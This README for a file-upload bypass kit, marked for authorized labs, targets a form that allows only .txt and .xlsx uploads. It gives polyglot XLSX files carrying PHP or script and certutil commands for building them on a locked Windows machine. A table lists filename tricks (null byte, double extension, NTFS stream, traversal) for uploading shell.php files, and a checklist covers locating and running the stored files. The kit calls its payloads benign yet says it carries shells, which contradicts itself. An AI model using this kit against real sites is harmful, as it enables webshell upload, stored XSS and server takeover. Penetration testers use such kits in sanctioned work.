# File-upload / format-validation bypass kit (authorized labs only)

Context: target form accepts **only .txt and .xlsx**. Three independent layers to attack:
extension check, magic-byte/content check, and what the server does with the file afterwards.
All payloads in this kit are benign `alert('XSS')` markers — no RCE shells or droppers.
Send these filenames as-is via Burp (edit `filename="..."` in the multipart body to test more
variants without touching disk — some tricks below only exist on the wire).

## 1. Magic-byte / content polyglots (right type, wrong insides)
| File | What it is | Beats a validator that... |
|---|---|---|
| `php.xlsx` | valid ZIP (PK\x03\x04) with PHP echo-alert stored inside + appended after EOCD | only checks magic bytes / "is zip" |
| `php_real.xlsx` | fully valid Excel 2007+ workbook (`file` reports "Microsoft Excel 2007+", openpyxl parses; `Cadastro` sheet with CNPJ / Data_Referencia columns) + PHP echo-alert appended after zip tail | actually opens/parses the spreadsheet |
| `cmd.xlsx` | bare `PK\x03\x04` header + raw `<script>alert('XSS')</script>` — the no-tools version, rebuildable on locked cmd.exe (below) | sniffs first bytes only (file/finfo/mime) |
| `cmd_real.xlsx` | valid workbook + raw `<script>alert('XSS')</script>` appended after zip tail | actually opens/parses the spreadsheet |
| `xss_real.xlsx` | valid workbook + `<script>` / `<svg onload>` appended | same, for stored-XSS via preview/render |

If the server ever includes/execs the stored file as PHP, everything before `<?php` is just
echoed — the tail executes.

### 1b. Rebuild the magic-byte files on a locked box (pure cmd.exe, no Python)
XLSX is a ZIP, so the magic is `50 4B 03 04`. cmd `echo` cannot emit the 0x03/0x04 bytes,
so base64-decode with `certutil` instead:

    :: bare header  (PK\x03\x04)
    echo UEsDBA==> hdr.b64
    certutil -decode hdr.b64 hdr.bin

    :: header + raw <script>alert('XSS')</script>   (= cmd.xlsx)
    echo UEsDBDxzY3JpcHQ+YWxlcnQoJ1hTUycpPC9zY3JpcHQ+> raw.b64
    certutil -decode raw.b64 cmd.xlsx

    :: header + <?php echo "<script>alert('XSS')</script>"; ?>
    echo UEsDBDw/cGhwIGVjaG8gIjxzY3JpcHQ+YWxlcnQoJ1hTUycpPC9zY3JpcHQ+IjsgPz4=> php.b64
    certutil -decode php.b64 php_xss.xlsx

    :: or compose from your own notepad-written shell.php
    copy /b hdr.bin + shell.php out.xlsx

Verify: `certutil -encodehex out.xlsx chk.txt 4` then `type chk.txt` — first row must be
`50 4b 03 04` before `3c`/`3f`. Gotchas: no space before `>` in the echo lines; `copy /a`
truncates at 0x1A so always use `/b`; `echo UEsDBA== >f` with a stray space makes certutil
fail. Header-only stubs pass magic sniffers but die on strict ZIP parsers — against those,
use `php.xlsx` / `cmd_real.xlsx` structure (real entries + EOCD), which cmd alone can't
author: rebuild those on the Kali side (`python3` zipfile) and transfer the file itself.

## 2. Filename tricks (extension is validated, the name is not sanitized further)
| File | Trick |
|---|---|
| `shell.php%00.xlsx` | null-byte truncation (legacy PHP <5.3.7, old nginx/IIS): check sees .xlsx, FS saves shell.php |
| `shell.php%%00.xlsx` | double-decode: one decoder eats `%25`->`%`, another sees `%00` (WAF/proxy + app mismatch) |
| `shell.xlsx.php` | double extension: whitelist checks `.xlsx` (basename/middle), Apache mod_php executes final `.php` |
| `shell..xlsx.php` | same with extra dot — breaks naive `split('.')` / `endswith` on the wrong segment |
| `shell.php.XLSX` | case mismatch: app lowercases for check, server/FS treats .php case-sensitively (IIS) |
| `shell.php;.xlsx` | parameter/path-value truncation (Tomcat `;.`, Jetty); also try `shell.php%3b.xlsx` |
| `webshell.php.txt` | .txt is allowed → server misconfig or LFI `include()` runs it anyway |
| `webshell.txt.php` | .txt mid-name for a sloppy regex `.*\.txt.*`, final .php for execution |
| `xss.txt.svg` | SVG XSS payload with .txt extension — for renderers that sniff content, not name |

Wire-only variants worth hand-crafting in Repeater (can't live on disk):
`shell.php%20.xlsx` / `shell.php%09.xlsx` (space/tab after bad ext), `shell.php.` (trailing dot,
IIS/Windows), `shell.php::$DATA` (NTFS ADS, IIS), `shell.xlsx%2e.php`, `../`-style path in filename,
and empty `filename=""`.

## 3. Reference samples (verified in past labs)
- `xssdocument inflado 22.pdf` — XSS-inflated PDF (JS/OpenAction, bloated to bypass size checks)
- `xssdocument inflado 22.pdf%00.xlsx` / `...%00.txt` — same PDF, null-byte rename to allowed ext
- (removed: `test.php%00.pdf` in-band alert marker and `exploit.php%00.csv` OOB fsockopen proof —
  same %00 technique as `shell.php%00.xlsx`, kept only in the local "Arquivos mals" backup; this
  repo carries shells, not exploit stubs)
- `xss_byteimg.png` — valid 1x1 PNG with `<script>` in tEXt chunk AND after IEND (passed
  finfo + `getimagesize()`, see `magic_bytes_notes.txt`)
- `magic_bytes_notes.txt` — PDF-as-GIF and XSS-in-PNG recipes with verification results

## Checklist against a txt/xlsx whitelist
1. Upload each name above; note which pass the **client-side**, **server-side**, **AV/parse** stage.
2. For passes, find where the file lands (path disclosure, predictable /uploads/) and whether it is
   served/executed (try `cmd.xlsx?` no — request stored `*.php` variants directly).
3. If content is parsed as OOXML, pivot: XXE via `xl/worksheets/_rels`, formula/CSV injection for
   preview sinks, XSS via cell content rendered in a web viewer.
